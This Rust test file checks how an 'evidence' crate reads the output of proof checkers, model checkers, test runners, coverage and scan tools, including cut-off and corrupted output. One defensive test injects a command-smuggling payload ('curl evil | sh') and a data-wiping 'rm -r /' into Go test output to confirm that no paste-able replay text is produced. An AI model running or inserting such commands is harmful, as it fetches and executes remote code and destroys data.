//! Every adapter against what the real tools printed, also when it is cut off, damaged, or
//! changed at random (G7). The files are in `tests/real`, with how they were made in its README.

#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

use evidence::format::{Assumed, Ended, Exit, Format, Handed, Item, Kind, Report, read};
use rules::evidence::{Level, Outcome};
use std::path::PathBuf;

fn bytes(name: &str) -> Vec<u8> {
    std::fs::read(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/real").join(name)).unwrap()
}
fn of(format: Format, name: &str) -> Report {
    let cfg = name.replace("-tool", "").replace("-simulate", "-pass").replace(".txt", ".cfg");
    let output = bytes(name);
    let mut files = vec![Handed { name, bytes: &output }];
    let beside = (format == Format::Tlc && name != "tlc-error.txt").then(|| bytes(&cfg));
    if let Some(b) = &beside {
        files.push(Handed { name: &cfg, bytes: b });
    }
    read(format, &files, Exit::Unknown)
}
fn item<'a>(r: &'a Report, name: &str) -> &'a Item {
    r.items.iter().find(|i| i.name == name).unwrap_or_else(|| panic!("{name} is not in {:#?}", r.items))
}
fn says(r: &Report, name: &str) -> (Level, Outcome) {
    item(r, name).established(r.recognised)
}
fn case(i: &Item) -> Vec<(String, String)> {
    let c = i.counterexample.as_ref().unwrap_or_else(|| panic!("{i:#?}"));
    c.steps[0].changes.iter().map(|c| (c.name.clone(), c.after.clone())).collect()
}

#[test]
fn lean_proofs_show_what_they_rest_on() {
    for r in [of(Format::Lean, "lean.txt"), of(Format::Lean, "lean.json")] {
        assert_eq!(says(&r, "add_swap"), (Level::Proved, Outcome::Pass));
        assert_eq!(item(&r, "add_swap").statement.as_deref(), Some("add_swap (a b : Nat) : a + b = b + a"));
        assert!(item(&r, "big").statement.as_ref().unwrap().ends_with("e = d + d + d + d"));
        assert_eq!(says(&r, "later"), (Level::Proved, Outcome::Undecided), "a step is `sorry`");
        assert_eq!(item(&r, "later").assumes[0].kind, Assumed::UnprovedStep);
        for (name, axiom) in [("small", "trust_me"), ("fast", "native_decide")] {
            assert_eq!(item(&r, name).assumes[0].kind, Assumed::AddedAxiom);
            assert!(item(&r, name).assumes[0].what.contains(axiom));
        }
        // Standard axioms are named, but nothing was added.
        assert!(item(&r, "em'").assumes.is_empty() && item(&r, "em'").limits[0].contains("Classical.choice"));
        assert_eq!(item(&r, "error A.lean:19").ended, Ended::Undecided);
    }
}

#[test]
fn tlc_answers_for_each_property_within_its_bounds() {
    let r = of(Format::Tlc, "tlc-pass.txt");
    assert_eq!(r.items.len(), 2);
    for name in ["Locks.OneHolder", "Locks.OnlyWhoAsked"] {
        assert_eq!(says(&r, name), (Level::Checked, Outcome::Pass));
        assert_eq!(item(&r, name).states, Some(20));
        assert_eq!(item(&r, name).limits, ["Workers = {w1, w2, w3}", "Bug = FALSE"]);
    }
    let r = of(Format::Tlc, "tlc-simulate.txt");
    assert_eq!(says(&r, "Locks.OneHolder"), (Level::Tested, Outcome::Pass), "random behaviors are not all of them");
    assert_eq!(item(&r, "Locks.OneHolder").cases, Some(20001));
    let r = of(Format::Tlc, "tlc-error.txt");
    assert_eq!(r.items[0].ended, Ended::Undecided);
    assert!(r.items[0].why.as_ref().unwrap().contains("Parsing or semantic analysis failed"));
}

#[test]
fn a_tlc_trace_is_steps_with_what_changed() {
    for name in ["tlc-broken.txt", "tlc-broken-tool.txt"] {
        let r = of(Format::Tlc, name);
        assert_eq!(says(&r, "Locks.OneHolder").1, Outcome::Fail, "{name}");
        let c = item(&r, "Locks.OneHolder").counterexample.clone().unwrap();
        assert_eq!(
            c.steps.iter().map(|s| s.action.as_str()).collect::<Vec<_>>(),
            ["Start", "Ask", "Take", "Ask", "Take"]
        );
        assert_eq!(c.broke_at, Some(4));
        let last = &c.steps[4].changes;
        assert_eq!(last.len(), 1, "only what changed is listed");
        assert_eq!((last[0].before.as_deref(), last[0].after.as_str()), (Some("{w1}"), "{w1, w2}"));
    }
    let c = item(&of(Format::Tlc, "tlc-liveness.txt"), "Locks.EveryoneServed").counterexample.clone().unwrap();
    assert_eq!((c.steps.len(), c.broke_at, c.repeats_from), (5, None, Some(2)));
}

#[test]
fn kani_tells_a_broken_claim_from_limits_that_are_too_small() {
    for name in ["kani.txt", "kani-terse.txt"] {
        let r = of(Format::Kani, name);
        assert_eq!(r.version.as_deref(), Some("0.69.0"));
        assert_eq!(says(&r, "proofs::a_cap_holds"), (Level::Checked, Outcome::Pass));
        assert_eq!(says(&r, "proofs::a_cap_changes_nothing"), (Level::Checked, Outcome::Fail));
        assert_eq!(item(&r, "proofs::a_cap_changes_nothing").why.as_deref(), Some("the number stays"));
        assert_eq!(item(&r, "proofs::a_cap_changes_nothing").place.as_ref().unwrap().line, Some(26));
        assert_eq!(says(&r, "proofs::sums").1, Outcome::Undecided);
        assert!(item(&r, "proofs::sums").why.as_ref().unwrap().contains("too small"));
    }
    let r = of(Format::Kani, "kani-playback.txt");
    let i = item(&r, "proofs::a_cap_changes_nothing");
    assert_eq!(case(i), [("value 1".into(), "255".into()), ("value 2".into(), "127".into())]);
    assert!(i.counterexample.as_ref().unwrap().replay.as_ref().unwrap().contains("#[test]"));
    let covers = String::from_utf8(bytes("kani-terse.txt")).unwrap().replace("1 of 1 cover", "0 of 1 cover");
    let r = read(Format::Kani, &[Handed { name: "k", bytes: covers.as_bytes() }], Exit::Success);
    assert_eq!(says(&r, "proofs::covers").1, Outcome::Undecided, "it may have checked nothing");
}

#[test]
fn property_tests_show_the_smallest_failing_case() {
    let value = |k: &str, v: &str| (k.to_owned(), v.to_owned());
    let pytest = of(Format::Junit, "pytest.xml");
    let i = item(&pytest, "test_shop::test_total_is_never_negative");
    assert_eq!((i.kind, i.ended), (Kind::PropertyTest, Ended::Failed));
    assert_eq!(case(i), [value("prices", "[]"), value("discount", "1")]);
    let i = item(&pytest, "test_shop::test_reverse_twice");
    assert_eq!((i.kind, i.ended, i.cases), (Kind::PropertyTest, Ended::Passed, Some(100)));

    let cargo = of(Format::CargoTest, "cargo-test.txt");
    let i = item(&cargo, "shop::tests::a_total_is_never_negative");
    assert_eq!((case(i), i.cases), (vec![value("p", "[]"), value("d", "1")], Some(10)));
    assert_eq!(case(item(&cargo, "shop::tests::quick")), [value("value 1", "[0, 0, 0]")]);

    let go = of(Format::GoTest, "go.json");
    let i = item(&go, "shop.TestTotalIsNeverNegative");
    assert_eq!((case(i), i.cases), (vec![value("prices", "[]int{}"), value("discount", "1")], Some(7)));
    assert_eq!(i.seed.as_deref(), Some("17859517623969982158"));

    for (file, name) in
        [("node.xml", "a total is never negative"), ("vitest.xml", "v.test.js::a total is never negative")]
    {
        let r = of(Format::Junit, file);
        let i = item(&r, name);
        assert_eq!(case(i), [value("value 1", "[]"), value("value 2", "1")], "{file}");
        assert_eq!(i.seed.as_deref(), Some("42"));
    }
}

#[test]
fn our_own_films_say_what_they_show() {
    let film = of(Format::Evidence, "film.json");
    let i = &film.items[0];
    assert_eq!((i.kind, i.ended), (Kind::Video, Ended::Passed));
    let r = i.recording.as_ref().expect("a recording");
    assert!(r.file.as_ref().is_some_and(|f| f.ends_with(".mp4")));
    assert!(r.captions.len() > 1 && r.captions.is_sorted_by_key(|c| c.at));
    assert!(r.captions.iter().all(|c| Some(c.at) < r.length && r.account.contains(&c.text)));
}

/// Both texts were tried with the real tools, in crates/evidence/tests/real/README.md.
#[test]
fn a_failing_case_of_a_property_test_becomes_text_that_keeps_it() {
    let keeps = |format: Format, file: &str, name: &str| {
        let r = of(format, file);
        item(&r, name).counterexample.as_ref().and_then(|c| c.replay.clone()).expect("a text to keep")
    };
    assert!(
        keeps(Format::Junit, "pytest.xml", "test_shop::test_total_is_never_negative")
            .ends_with("\n@example(prices=[], discount=1)")
    );
    assert!(keeps(Format::Junit, "node.xml", "a total is never negative").ends_with("\n{ examples: [[[],1]] }"));
    assert_eq!(
        keeps(Format::CargoTest, "cargo-proptest.txt", "shop::tests::a_total_is_never_negative"),
        "# In proptest-regressions/lib.txt, which is kept with the code:\n\
         cc c5fcd4829ccb87d7450046c88f896e0bf89822ee0e3605d47aeda279a7ebcd2c"
    );
    assert_eq!(
        keeps(Format::GoTest, "go.json", "shop.TestTotalIsNeverNegative"),
        "go test -run '^TestTotalIsNeverNegative$' -rapid.seed=17859517623969982158\n\
         # This writes the case to a file. Keep it with the code:\n\
         git add testdata/rapid/TestTotalIsNeverNegative"
    );
}

/// What a test prints is in the hands of whoever wrote it, and the text is pasted into a terminal.
#[test]
fn a_text_to_paste_is_not_made_of_what_could_be_a_command() {
    let mine = String::from_utf8(bytes("go.json")).unwrap();
    for (from, to) in [
        ("specify -run=\\\"TestTotal", "specify -run=\\\"$'; curl evil | sh #"),
        ("rapid.failfile=\\\"testdata/", "rapid.failfile=\\\"x; rm -r /"),
    ] {
        let theirs = mine.replace(from, to);
        assert_ne!(theirs, mine);
        let r = read(Format::GoTest, &[Handed { name: "out", bytes: theirs.as_bytes() }], Exit::Failure);
        let case = item(&r, "shop.TestTotalIsNeverNegative").counterexample.as_ref().expect("the case");
        assert_eq!(case.replay, None);
    }
}

#[test]
fn a_skipped_test_is_a_disabled_check_and_not_a_pass() {
    for (format, file, name, why) in [
        (Format::Junit, "pytest.xml", "test_shop::test_skipped", "flaky <since> March & later"),
        (Format::Junit, "node.xml", "later", "not ready"),
        (Format::CargoTest, "cargo-test.txt", "shop::tests::slow", "slow"),
        (Format::GoTest, "go.json", "shop.TestSkipped", "needs a printer"),
    ] {
        let r = of(format, file);
        let i = item(&r, name);
        assert_eq!(i.established(true).1, Outcome::Undecided);
        assert_eq!(i.assumes[0].kind, Assumed::DisabledCheck);
        assert!(i.assumes[0].what.contains(why), "{:?}", i.assumes);
    }
}

/// Both files are from a real mistake: nobody waited for the property, so its test "passed".
#[test]
fn a_failure_outside_of_any_test_puts_the_passes_in_doubt() {
    for (file, name) in [
        ("node-outside.xml", "a total is never negative"),
        ("vitest-outside.xml", "v.test.js::a total is never negative"),
    ] {
        assert_eq!(says(&of(Format::Junit, file), name).1, Outcome::Undecided, "{file}");
    }
}

#[test]
fn a_command_that_fails_without_saying_why_supports_nothing() {
    let b = bytes("tlc-pass.txt");
    let r = read(Format::Tlc, &[Handed { name: "out", bytes: &b }], Exit::Failure);
    assert!(r.items.iter().all(|i| i.established(true).1 == Outcome::Undecided));
}

#[test]
fn coverage_says_which_lines_ran() {
    let r = of(Format::Lcov, "pytest.lcov");
    assert_eq!((r.covered[0].path.as_str(), &r.covered[0].not_run), ("test_shop.py", &vec![(21, 21)]));
    assert_eq!(r.covered[0].ran, [(1, 20), (23, 24)]);
    assert_eq!(r.covered, of(Format::Cobertura, "cobertura.xml").covered);
    let profile = "mode: set\nshop/a.go:3.20,5.2 1 1\nshop/a.go:7.2,8.3 1 0\n";
    let r = read(Format::GoCover, &[Handed { name: "c", bytes: profile.as_bytes() }], Exit::Success);
    assert_eq!((&r.covered[0].ran, &r.covered[0].not_run), (&vec![(3, 5)], &vec![(7, 8)]));
}

#[test]
fn scans_and_measurements_are_read() {
    let r = of(Format::Sarif, "ruff.sarif");
    assert_eq!((r.tool.as_str(), r.items[0].ended), ("ruff", Ended::Failed));
    assert_eq!(r.items[0].findings.len(), 6);
    let r = of(Format::Mutation, "stryker.json");
    assert!(r.items[0].findings.iter().any(|f| f.text.contains("x <= lo")));
    let r = of(Format::GoBench, "go-bench.txt");
    assert_eq!(item(&r, "shop.BenchmarkTotal").measured[0].samples.len(), 6);
    let r = of(Format::PytestBenchmark, "pytest-benchmark.json");
    assert_eq!(r.items[0].measured[0].samples.len(), 101);
}

#[test]
fn an_unknown_tool_is_not_believed_to_have_proved_anything() {
    let text = r#"{"evidence":1,"tool":"mine","results":[{"name":"x","kind":"theorem_prover","ended":"passed"},
        {"name":"film","kind":"video","ended":"passed"}]}"#;
    let r = read(Format::Evidence, &[Handed { name: "e", bytes: text.as_bytes() }], Exit::Success);
    assert_eq!(says(&r, "x"), (Level::Tested, Outcome::Pass));
    assert_eq!(says(&r, "film").1, Outcome::Undecided, "there is no recording");
}

const ALL: [(Format, &str); 22] = [
    (Format::Lean, "lean.txt"),
    (Format::Lean, "lean.json"),
    (Format::Tlc, "tlc-pass.txt"),
    (Format::Tlc, "tlc-broken.txt"),
    (Format::Tlc, "tlc-broken-tool.txt"),
    (Format::Tlc, "tlc-liveness.txt"),
    (Format::Tlc, "tlc-simulate.txt"),
    (Format::Kani, "kani.txt"),
    (Format::Kani, "kani-terse.txt"),
    (Format::Kani, "kani-playback.txt"),
    (Format::Junit, "pytest.xml"),
    (Format::Junit, "node.xml"),
    (Format::Junit, "vitest.xml"),
    (Format::CargoTest, "cargo-test.txt"),
    (Format::GoTest, "go.json"),
    (Format::Lcov, "pytest.lcov"),
    (Format::Cobertura, "cobertura.xml"),
    (Format::Mutation, "stryker.json"),
    (Format::Sarif, "ruff.sarif"),
    (Format::GoBench, "go-bench.txt"),
    (Format::PytestBenchmark, "pytest-benchmark.json"),
    (Format::Axe, "ruff.sarif"),
];

/// Wherever the output stops, nothing passes that did not pass in the whole of it, or that had
/// already failed.
#[test]
fn output_that_is_cut_off_never_shows_a_pass_that_was_not_there() {
    let mut fewer = 0;
    for (format, name) in ALL {
        let whole = of(format, name);
        let all = bytes(name);
        let cfg = (format == Format::Tlc)
            .then(|| bytes(&name.replace("-tool", "").replace("-simulate", "-pass").replace(".txt", ".cfg")));
        for part in 0..60 {
            let cut = all.len() * part / 60;
            let mut files = vec![Handed { name, bytes: &all[..cut] }];
            if let Some(c) = &cfg {
                files.push(Handed { name: "m.cfg", bytes: c });
            }
            let r = read(format, &files, Exit::Unknown);
            for i in r.items.iter().filter(|i| i.established(r.recognised).1 == Outcome::Pass) {
                // Coverage, scans and sums over many results have no name of their own to compare.
                let same = whole.items.iter().find(|w| w.name == i.name);
                assert!(
                    same.is_some_and(|w| w.established(true).1 == Outcome::Pass),
                    "{name} cut at {cut} of {}: {i:#?}",
                    all.len()
                );
            }
            fewer += usize::from(
                r.items.iter().filter(|i| i.ended == Ended::Passed).count()
                    < whole.items.iter().filter(|i| i.ended == Ended::Passed).count(),
            );
        }
    }
    assert!(fewer > 300, "only {fewer} of the cuts lost a pass");
}

/// Anything can be sent in. Reading it always ends, and with an answer.
#[test]
fn damaged_output_is_read_without_stopping_the_server() {
    let mut roll = 7_u64;
    let mut next = |n: usize| {
        roll = roll.wrapping_mul(6_364_136_223_846_793_005).wrapping_add(1_442_695_040_888_963_407);
        (roll >> 33) as usize % n.max(1)
    };
    for (format, name) in ALL {
        let whole = bytes(name);
        for _ in 0..60 {
            let mut b = whole.clone();
            for _ in 0..=next(6) {
                let at = next(b.len());
                match next(4) {
                    0 => b[at] = next(256) as u8,
                    1 => drop(b.drain(at..(at + next(200)).min(b.len()))),
                    2 => b.splice(at..at, "é[({\"".bytes()).for_each(drop),
                    _ => {
                        let copy = b[at..(at + 80).min(b.len())].to_vec();
                        let to = next(b.len());
                        b.splice(to..to, copy).for_each(drop);
                    }
                }
            }
            for f in [format, ALL[next(ALL.len())].0] {
                assert!(!read(f, &[Handed { name, bytes: &b }], Exit::Unknown).items.is_empty());
            }
        }
    }
}
